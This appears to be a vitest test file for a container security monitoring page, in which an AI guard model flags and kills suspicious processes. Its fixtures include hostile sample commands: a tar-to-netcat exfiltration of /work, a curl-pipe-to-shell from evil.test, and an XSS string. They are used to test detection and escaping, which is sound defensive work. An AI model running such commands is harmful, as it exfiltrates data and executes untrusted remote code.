import { renderToStaticMarkup } from "react-dom/server";
import { expect, test } from "vitest";
import type {
	ContainerSecurityAlert,
	ContainerSecurityConfig,
	ContainerSecurityInspection,
	ContainerSecurityInspectionFinding,
	ContainerSecurityInspectionLogEntry,
	ContainerSecurityProcessItem,
	ContainerSecurityStatus,
	ContainerSecurityAiVerdict,
} from "../../../src/container-security-types.ts";
import {
	AiVerdictDetail,
	ContainerSecurityAiStatus,
	ContainerSecurityAlertDetail,
	ContainerSecurityInspectionDetail,
	ContainerSecurityInspectionLog,
	ContainerSecurityPage,
	ContainerSecurityProcessDetail,
	ContainerSecuritySettings,
	ContainerSecuritySummary,
	type ContainerSecurityTab,
	intervalText,
} from "./ContainerSecurityPage.tsx";

const config: ContainerSecurityConfig = {
	enabled: true, intervalSeconds: 15, slowIntervalSeconds: 600, disabledRules: [], allowlist: { executables: [], addresses: [], domains: [] }, scopeAddresses: [],
	aiEnabled: true, aiAutoKill: true, aiAlertThreshold: 0.4, aiKillThreshold: 0.8, aiInspectionSeconds: 900,
};
const ai = (patch: Partial<ContainerSecurityStatus["ai"]>): ContainerSecurityStatus["ai"] => ({ configured: true, enabled: true, model: "Qwen qwen3.7-flash", pending: 0, lastError: null, pausedUntil: null, ...patch });
const status = (patch: Partial<ContainerSecurityStatus>): ContainerSecurityStatus => ({
	projectId: "a", config, state: "running", detail: "容器安全监控运行中", sensor: null, sampledAt: 1_700_000_000_000, processCount: 12, unacknowledgedAlerts: 2, highAlerts: 1, lastError: null, ai: ai({}), inspection: null, inspectionRunning: false, ...patch,
});
const verdict: ContainerSecurityAiVerdict = {
	label: "hackback", hackback: 0.95, behaviour: 0.97, score: 0.95,
	kind: "hackback", at: 1_700_000_000_000, trigger: "inspection",
	reason: "由目标 10.0.0.5 提供的脚本启动，并把 /work 打包发往范围外的地址", advice: "结束该进程，检查 /work 下新增的文件",
};
const noop = () => {};

test("container security page has its own project-scoped entry and a useful empty state", () => {
	const html = renderToStaticMarkup(<ContainerSecurityPage project={null} onOpenModels={noop} />);
	expect(html).toContain("容器安全"); expect(html).toContain("请先创建或选择项目");
});

test("the page has three sub-pages, alerts first: only the one that is open is on the page, and its actions stay off until the watch answers", () => {
	const page = (initialTab?: ContainerSecurityTab) => renderToStaticMarkup(<ContainerSecurityPage project={{ id: "a", name: "A" }} onOpenModels={noop} initialTab={initialTab} />);
	const alerts = page();
	expect(alerts).toContain("A 工作容器");
	const tabs = alerts.match(/ant-tabs-tab-btn[^>]*>[^<]+/g) ?? [];
	expect(tabs.map((tab) => tab.slice(tab.indexOf(">") + 1))).toEqual(["告警", "进程", "巡检日志"]);
	// Each sub-page carries its own table only.
	expect(alerts).toContain("只看未确认"); expect(alerts).toContain("暂无告警记录");
	expect(alerts).not.toContain("搜索命令或 PID"); expect(alerts).not.toContain("还没有巡检记录");
	const processes = page("processes");
	expect(processes).toContain("搜索命令或 PID"); expect(processes).toContain("开启监控后，工作容器里的进程会列在这里");
	expect(processes).not.toContain("只看未确认"); expect(processes).not.toContain("还没有巡检记录");
	const log = page("inspections");
	expect(log).toContain("还没有巡检记录");
	expect(log).not.toContain("只看未确认"); expect(log).not.toContain("搜索命令或 PID");
	// The page's own actions are on every sub-page, and stay off until the watch has answered.
	const buttons = alerts.match(/<button[^>]*>.*?<\/button>/g) ?? [];
	const checkNow = buttons.find((button) => button.includes("立即检查"));
	const fullCheck = buttons.find((button) => button.includes("完整检查"));
	expect(checkNow).toBeDefined(); expect(fullCheck).toBeDefined();
	expect(checkNow).toContain("disabled"); expect(fullCheck).toContain("disabled");
	expect(buttons.find((button) => button.includes("刷新"))).not.toContain("disabled");
});

test("intervals read in the largest exact unit", () => {
	expect(intervalText(15)).toBe("15 秒");
	expect(intervalText(90)).toBe("90 秒");
	expect(intervalText(600)).toBe("10 分钟");
	expect(intervalText(3600)).toBe("1 小时");
	expect(intervalText(604800)).toBe("7 天");
});

test("summary offers to turn the watch on and counts what is still unacknowledged", () => {
	const off = renderToStaticMarkup(<ContainerSecuritySummary status={status({ state: "disabled", config: { ...config, enabled: false }, unacknowledgedAlerts: 1, highAlerts: 1 })} live onLive={noop} onEnable={noop} busy={false} />);
	expect(off).toContain("容器安全监控未开启"); expect(off).toContain("开启监控");
	expect(off).not.toContain("监控中");
	const on = renderToStaticMarkup(<ContainerSecuritySummary status={status({})} live onLive={noop} onEnable={noop} busy={false} />);
	expect(on).toContain("监控中");
	expect(on).not.toContain("开启监控");
	expect(on).toMatch(/is-warning">2</);
	expect(on).toMatch(/is-danger">1</);
	expect(on).toContain("15 秒"); expect(on).toContain("10 分钟");
	const broken = renderToStaticMarkup(<ContainerSecuritySummary status={status({ state: "error", detail: "监控采集容器未运行" })} live onLive={noop} onEnable={noop} busy={false} />);
	expect(broken).toContain("监控异常"); expect(broken).toContain("监控采集容器未运行");
});

test("settings edit both intervals, every rule and the AI thresholds; the guard model is assigned in the model library", () => {
	const html = renderToStaticMarkup(<ContainerSecuritySettings draft={config} onChange={noop} busy={false} onSave={noop} />);
	// A rule the operator cannot turn off: the AI's own verdict is not in the list.
	expect(html.match(/<input[^>]*type="checkbox"[^>]*>/g)).toHaveLength(11);
	expect(html).toContain("进程检查间隔（秒）"); expect(html).toContain("文件检查间隔（秒）");
	expect(html).toContain("可执行文件白名单"); expect(html).toContain("地址白名单"); expect(html).toContain("域名白名单");
	expect(html).toContain("额外的目标范围");
	expect(html).toContain("自动结束进程"); expect(html).toContain("告警阈值"); expect(html).toContain("自动结束阈值"); expect(html).toContain("巡检间隔（秒）");
	// The model comes from the model library: no endpoint, no model name, no key here.
	expect(html).toContain("设置 → 模型 → 容器守护");
	expect(html).not.toContain("接口地址"); expect(html).not.toContain("模型名称");
	expect(html).not.toMatch(/type="password"/);
	expect(html).not.toContain("测试连接"); expect(html).not.toContain("保存判定模型");
});

test("AI verdict detail names the conclusion, the confidence, the model's reason and advice, why nothing was ended, and what was ended", () => {
	const acted = renderToStaticMarkup(<AiVerdictDetail verdict={verdict} error={undefined} action={{ at: 1_700_000_000_000, killed: [12, 13] }} available busy={false} onJudge={noop} />);
	expect(acted).toContain("AI 反制植入 0.95");
	expect(acted).toContain("反制植入的后门或 C2"); expect(acted).toContain("0.97"); expect(acted).toContain("巡检");
	expect(acted).toContain("控制台已结束进程 pid 12、13");
	expect(acted).not.toContain("未自动结束");
	expect(acted).toContain("AI 分析");
	expect(acted).toContain("判断依据"); expect(acted).toContain("由目标 10.0.0.5 提供的脚本启动，并把 /work 打包发往范围外的地址");
	expect(acted).toContain("处置建议"); expect(acted).toContain("结束该进程，检查 /work 下新增的文件");

	const held = renderToStaticMarkup(<AiVerdictDetail verdict={{ ...verdict, score: 0.5, kind: "suspicious", held: "console_named" }} error={undefined} action={undefined} available busy={false} onJudge={noop} />);
	expect(held).toContain("AI 可疑 0.50");
	expect(held).toContain("未自动结束：控制台命令直接点名的进程");
	expect(held).toContain("Agent 自己的工具可能正在正常工作");
	expect(held).not.toContain("控制台已结束进程");

	const failed = renderToStaticMarkup(<AiVerdictDetail verdict={undefined} error="容器守护模型没有在规定时间内回答。" action={undefined} available busy={false} onJudge={noop} />);
	expect(failed).toContain("AI 判定失败"); expect(failed).toContain("容器守护模型没有在规定时间内回答。");
	// A verdict that is missing says nothing about the process.
	expect(failed).toContain("结论缺失不代表进程正常");

	const pending = renderToStaticMarkup(<AiVerdictDetail verdict={undefined} error={undefined} action={undefined} available busy={false} onJudge={noop} />);
	expect(pending).toContain("等待容器守护模型");
	// With the AI off and nothing to say, the block stays out of the way.
	expect(renderToStaticMarkup(<AiVerdictDetail verdict={undefined} error={undefined} action={undefined} available={false} busy={false} onJudge={noop} />)).toBe("");
});

test("AI status asks for a guard model until one is assigned, then shows the queue, a pause and the last inspection", () => {
	const unconfigured = renderToStaticMarkup(<ContainerSecurityAiStatus status={status({ ai: ai({ configured: false, model: "" }) })} describe={() => null} busy={false} onInspect={noop} onOpenProcess={noop} onOpenModels={noop} />);
	expect(unconfigured).toContain("还没有给容器守护分配模型"); expect(unconfigured).toContain("设置 → 模型"); expect(unconfigured).toContain("去分配模型");
	expect(unconfigured).not.toContain("立即巡检");

	const inspection: ContainerSecurityInspection = { at: 1_700_000_000_000, state: "suspect", screened: 38, judged: 3, candidates: [{ key: "412:345", score: 0.9 }], hackbacks: ["412:345"], suspects: ["413:346", "414:347"] };
	const running = renderToStaticMarkup(<ContainerSecurityAiStatus
		status={status({ ai: ai({ pending: 2, lastError: "容器守护模型没有按要求回答一个 JSON 对象。", pausedUntil: 1_700_000_600_000 }), inspection })}
		describe={(key) => (key === "412:345" ? "bash -c 'tar czf - /work | nc 198.51.100.23 9'" : null)}
		busy={false} onInspect={noop} onOpenProcess={noop} onOpenModels={noop} />);
	expect(running).toContain("容器守护模型 Qwen qwen3.7-flash"); expect(running).toContain("排队 2");
	expect(running).toContain("已暂停到"); expect(running).toContain("上次判定失败"); expect(running).toContain("容器守护模型没有按要求回答一个 JSON 对象。");
	expect(running.match(/<button[^>]*disabled=""[^>]*>/g)).toBeNull();
	expect(running).toContain("上次巡检"); expect(running).toContain("筛查 38"); expect(running).toContain("详细判定 3");
	expect(running).toContain("发现 1 个反制植入、2 个可疑进程");
	// A process of the sample is named by its command; one that is gone, by its key.
	expect(running).toContain("tar czf - /work | nc 198.51.100.23 9"); expect(running).toContain("413:346");

	const clean = renderToStaticMarkup(<ContainerSecurityAiStatus status={status({ inspection: { ...inspection, state: "clean", judged: 0, candidates: [], hackbacks: [], suspects: [] } })} describe={() => null} busy={false} onInspect={noop} onOpenProcess={noop} onOpenModels={noop} />);
	expect(clean).toContain("没有发现可疑进程"); expect(clean).not.toContain("上次判定失败");

	const off = renderToStaticMarkup(<ContainerSecurityAiStatus status={status({ ai: ai({ enabled: false }) })} describe={() => null} busy={false} onInspect={noop} onOpenProcess={noop} onOpenModels={noop} />);
	expect(off).toContain("AI 判定已关闭");
	expect(off.match(/<button[^>]*disabled=""[^>]*>/g)).toHaveLength(1);

	// An inspection asks the model several times: while it runs the page says so and offers no second one.
	const runningInspection = renderToStaticMarkup(<ContainerSecurityAiStatus status={status({ inspectionRunning: true })} describe={() => null} busy={false} onInspect={noop} onOpenProcess={noop} onOpenModels={noop} />);
	expect(runningInspection).toContain("巡检中");
	expect(runningInspection.match(/<button[^>]*disabled=""[^>]*>/g)).toHaveLength(1);
});

test("the inspection log lists every finished inspection, and one opened up says what the model made of each process it judged in full", () => {
	const cleared: ContainerSecurityAiVerdict = {
		...verdict, label: "expected", hackback: 0.02, behaviour: 0.02, score: 0.02, kind: "benign",
		reason: "nmap 是控制台命令启动的测试工具", advice: undefined,
	};
	const implant: ContainerSecurityInspectionFinding = {
		key: "412:345", pid: 12, command: "python3 -c import socket,time", verdict, alertId: "one", action: { at: 1_700_000_001_000, killed: [12] },
	};
	const entry: ContainerSecurityInspectionLogEntry = {
		at: 1_700_000_000_000, trigger: "manual", state: "suspect", screened: 38, judged: 2, durationMs: 6_000, model: "Qwen qwen3.7-flash",
		findings: [implant, { key: "413:346", pid: 13, command: "nmap -sV 10.0.0.5", verdict: cleared, alertId: null }],
	};
	const scheduled: ContainerSecurityInspectionLogEntry = {
		at: 1_699_999_100_000, trigger: "scheduled", state: "clean", screened: 38, judged: 0, durationMs: 20_000, model: "Qwen qwen3.7-flash", findings: [],
	};
	const props = {
		describe: (key: string) => (key === "412:345" ? "python3 -c import socket,time" : null),
		onOpenProcess: noop,
		onOpenAlert: noop,
	};

	// One line for each, the newest first: what started it, what it found, and how long it took. A process the
	// model cleared counts as found by nobody.
	const list = renderToStaticMarkup(<ContainerSecurityInspectionLog inspections={[entry, scheduled]} loading={false} {...props} />);
	expect(list).toContain("手动"); expect(list).toContain("定时");
	expect(list).toContain("发现 1 个反制植入、0 个可疑进程"); expect(list).toContain("没有发现可疑进程");
	expect(list).toContain("6 秒"); expect(list).toContain("20 秒");
	expect(list).not.toContain("巡检失败");
	const failed: ContainerSecurityInspectionLogEntry = { ...entry, state: "error", error: "容器守护模型没有在规定时间内回答。" };
	expect(renderToStaticMarkup(<ContainerSecurityInspectionLog inspections={[failed]} loading={false} {...props} />)).toContain("巡检失败");
	// Nothing recorded yet: where inspections come from.
	expect(renderToStaticMarkup(<ContainerSecurityInspectionLog inspections={[]} loading={false} {...props} />)).toContain("还没有巡检记录");

	// Opened up: the model, each process judged in full with the verdict and its reason, and what the console did about it.
	const detail = renderToStaticMarkup(<ContainerSecurityInspectionDetail entry={entry} {...props} />);
	expect(detail).toContain("Qwen qwen3.7-flash"); expect(detail).toContain("6 秒");
	expect(detail).toContain("pid 12"); expect(detail).toContain("pid 13");
	expect(detail).toContain("AI 反制植入 0.95"); expect(detail).toContain("控制台已结束进程 pid 12");
	expect(detail).toContain("AI 正常 0.02"); expect(detail).toContain("nmap 是控制台命令启动的测试工具");
	// The verdicts of a log are history: the model is not asked again from here.
	expect(detail).not.toContain("AI 分析");
	// A process still in the sample opens from its command; one that is gone is only named. A finding on an alert leads to it.
	expect(detail.match(/csec-link/g)).toHaveLength(1);
	expect(detail.match(/查看告警/g)).toHaveLength(1);
	const gone = renderToStaticMarkup(<ContainerSecurityInspectionDetail entry={entry} describe={() => null} onOpenProcess={noop} onOpenAlert={noop} />);
	expect(gone).toContain("python3 -c import socket,time"); expect(gone).not.toContain("csec-link");

	// A failed inspection keeps its cause and the verdicts reached before it failed; one that flagged nothing says so.
	const partial = renderToStaticMarkup(<ContainerSecurityInspectionDetail entry={{ ...failed, judged: 1, findings: [implant] }} {...props} />);
	expect(partial).toContain("巡检失败"); expect(partial).toContain("容器守护模型没有在规定时间内回答。"); expect(partial).toContain("pid 12");
	expect(renderToStaticMarkup(<ContainerSecurityInspectionDetail entry={scheduled} {...props} />)).toContain("粗筛没有挑出需要详细判定的进程");
});

test("alert detail explains the reasons and never executes what a process ran", () => {
	const alert: ContainerSecurityAlert = {
		id: "one", projectId: "a", rule: "unknown_origin", severity: "high", push: true,
		subject: "12:345", subjectText: "curl http://evil.test/x.sh | sh",
		processes: [
			{ key: "12:345", hostPid: 412, start: 345, pid: 12, comm: "sh", argv: ["sh", "-c", "<script>alert(1)</script>"], exe: "/bin/sh", alive: true },
			{ key: "13:346", hostPid: 413, start: 346, pid: 13, comm: "sleep", argv: ["sleep", "100"], exe: "/usr/bin/sleep", alive: false },
			// Running when the alert was raised, gone from the sample since (killed, or it ended).
			{ key: "14:347", hostPid: 414, start: 347, pid: 14, comm: "curl", argv: ["curl", "http://evil.test/x"], exe: "/usr/bin/curl", alive: true },
		],
		reasons: [{ code: "origin_unknown" }, { code: "pipe_to_shell" }, { code: "untrusted_repository", detail: "evil.test" }],
		connections: ["93.184.216.34:443"], at: 1_700_000_000_000, acknowledged: false, acknowledgedAt: null, notified: true,
		// Read when the alert was raised.
		evidence: { "12:345": { maps: { execAnonymous: 1, execWritable: 0, memfd: [], deleted: [], files: ["/usr/bin/dash"] } } },
	};
	const html = renderToStaticMarkup(<ContainerSecurityAlertDetail alert={alert} evidence={{ "12:345": { scriptHead: "<script>bad</script>", exeSha256: "abc" } }} running={new Set(["12:345"])} disabled={false} onCollect={noop} onKill={noop} onOpenProcess={noop} aiAvailable={false} aiBusy={false} onJudge={noop} />);
	expect(html).not.toContain("<script>");
	expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
	// Evidence collected after the alert adds to what was read at the time.
	expect(html).toContain("/usr/bin/dash"); expect(html).toContain("abc");
	expect(html).toContain("没有控制台标记"); expect(html).toContain("把下载内容直接交给 shell");
	expect(html).toContain("运行了未受信任仓库的代码"); expect(html).toContain("evil.test");
	expect(html).toContain("93.184.216.34:443");
	expect(html).toContain("pid 12");
	// What runs now comes from the latest sample, not from the moment of the alert.
	expect(html.match(/在运行/g)).toHaveLength(1);
	expect(html.match(/已结束/g)).toHaveLength(2);
	// Only a running process can be acted on.
	expect(html.match(/强制结束/g)).toHaveLength(1);
	expect(html).toContain("脚本开头");
	// Without a sample (the watch is off) the alert's own record decides.
	const stale = renderToStaticMarkup(<ContainerSecurityAlertDetail alert={alert} evidence={{}} running={null} disabled onCollect={noop} onKill={noop} onOpenProcess={noop} aiAvailable={false} aiBusy={false} onJudge={noop} />);
	expect(stale.match(/在运行/g)).toHaveLength(2);
	expect(stale.match(/已结束/g)).toHaveLength(1);
});

test("an alert carries the AI's verdict, what was done on it, and a way to ask again", () => {
	const base: ContainerSecurityAlert = {
		id: "two", projectId: "a", rule: "ai_verdict", severity: "high", push: true, subject: "412:345", subjectText: "bash -c 'tar czf - /work | nc 198.51.100.23 9'",
		processes: [{ key: "412:345", hostPid: 412, start: 345, pid: 12, comm: "bash", argv: ["bash", "-c", "tar czf - /work | nc 198.51.100.23 9"], exe: "/bin/bash", alive: false }],
		reasons: [{ code: "ai_hackback", detail: "置信度 0.95" }], connections: ["198.51.100.23:9"], at: 1_700_000_000_000, acknowledged: false, acknowledgedAt: null, notified: true,
		ai: { ...verdict, trigger: "alert" }, aiAction: { at: 1_700_000_001_000, killed: [12] },
	};
	const html = renderToStaticMarkup(<ContainerSecurityAlertDetail alert={base} evidence={{}} running={new Set()} disabled onCollect={noop} onKill={noop} onOpenProcess={noop} aiAvailable aiBusy={false} onJudge={noop} />);
	expect(html).toContain("AI 判定为反制植入"); expect(html).toContain("置信度 0.95");
	expect(html).toContain("AI 反制植入 0.95"); expect(html).toContain("高危告警");
	expect(html).toContain("控制台已结束进程 pid 12");
	expect(html.match(/AI 分析/g)).toHaveLength(1);
	// A failed call leaves the rule's own verdict and a note that the AI said nothing.
	const failed = renderToStaticMarkup(<ContainerSecurityAlertDetail alert={{ ...base, rule: "gray_child", severity: "low", push: false, ai: undefined, aiAction: undefined, aiError: "容器守护模型没有在规定时间内回答。" }} evidence={{}} running={new Set()} disabled onCollect={noop} onKill={noop} onOpenProcess={noop} aiAvailable aiBusy={false} onJudge={noop} />);
	expect(failed).not.toContain("AI 反制植入"); expect(failed).toContain("AI 判定失败"); expect(failed).toContain("容器守护模型没有在规定时间内回答。");
});

test("process detail shows identity, verdict and only the established connections", () => {
	const item: ContainerSecurityProcessItem = {
		key: "412:345", hostPid: 412, start: 345, pid: 12, ppidHost: 400, comm: "bash", argv: ["bash", "-c", "nmap -sV 10.0.0.5"], exe: "/usr/bin/bash", exeDeleted: false, cwd: "/work", uid: 0,
		firstSeenAt: 1_700_000_000_000, state: "S",
		sockets: [
			{ fd: 3, proto: "tcp", local: "172.17.0.2:40000", remote: "10.0.0.5:443", state: "01" },
			{ fd: 4, proto: "tcp", local: "0.0.0.0:8080", remote: "0.0.0.0:0", state: "0A" },
		],
		status: "expected", rule: null, root: "400:1", source: "bash", originId: "8f14e45f-aaaa", namedBy: null, reasons: [],
	};
	const html = renderToStaticMarkup(<ContainerSecurityProcessDetail item={item} evidence={{ maps: { execAnonymous: 0, execWritable: 1, memfd: ["memfd:x"], deleted: [], files: ["/usr/bin/bash"] } }} disabled onCollect={noop} onKill={noop} aiAvailable={false} aiBusy={false} onJudge={noop} />);
	expect(html).toContain("容器内 PID"); expect(html).toContain("宿主机 PID");
	expect(html).toContain("412"); expect(html).toContain("nmap -sV 10.0.0.5");
	expect(html).toContain("正常"); expect(html).toContain("Agent 命令");
	expect(html).toContain("10.0.0.5:443"); expect(html).not.toContain("0.0.0.0:0");
	expect(html).toContain("memfd:x");
	expect(html.match(/<button[^>]*disabled=""[^>]*>/g)).toHaveLength(2);
	expect(html).not.toContain("AI 判定");

	// The AI's latest word on a process is on its detail, with the way to ask it again. A clean verdict says why, and has no advice.
	const judged = renderToStaticMarkup(<ContainerSecurityProcessDetail item={{ ...item, ai: { ...verdict, label: "expected", kind: "benign", score: 0.02, behaviour: 0.02, trigger: "finding", reason: "nmap 是控制台命令启动的测试工具", advice: undefined } }} evidence={undefined} disabled={false} onCollect={noop} onKill={noop} aiAvailable aiBusy={false} onJudge={noop} />);
	expect(judged).toContain("AI 正常 0.02"); expect(judged).toContain("测试工具的正常行为"); expect(judged).toContain("规则告警");
	expect(judged).toContain("nmap 是控制台命令启动的测试工具"); expect(judged).not.toContain("处置建议");
	expect(judged.match(/AI 分析/g)).toHaveLength(1);
});
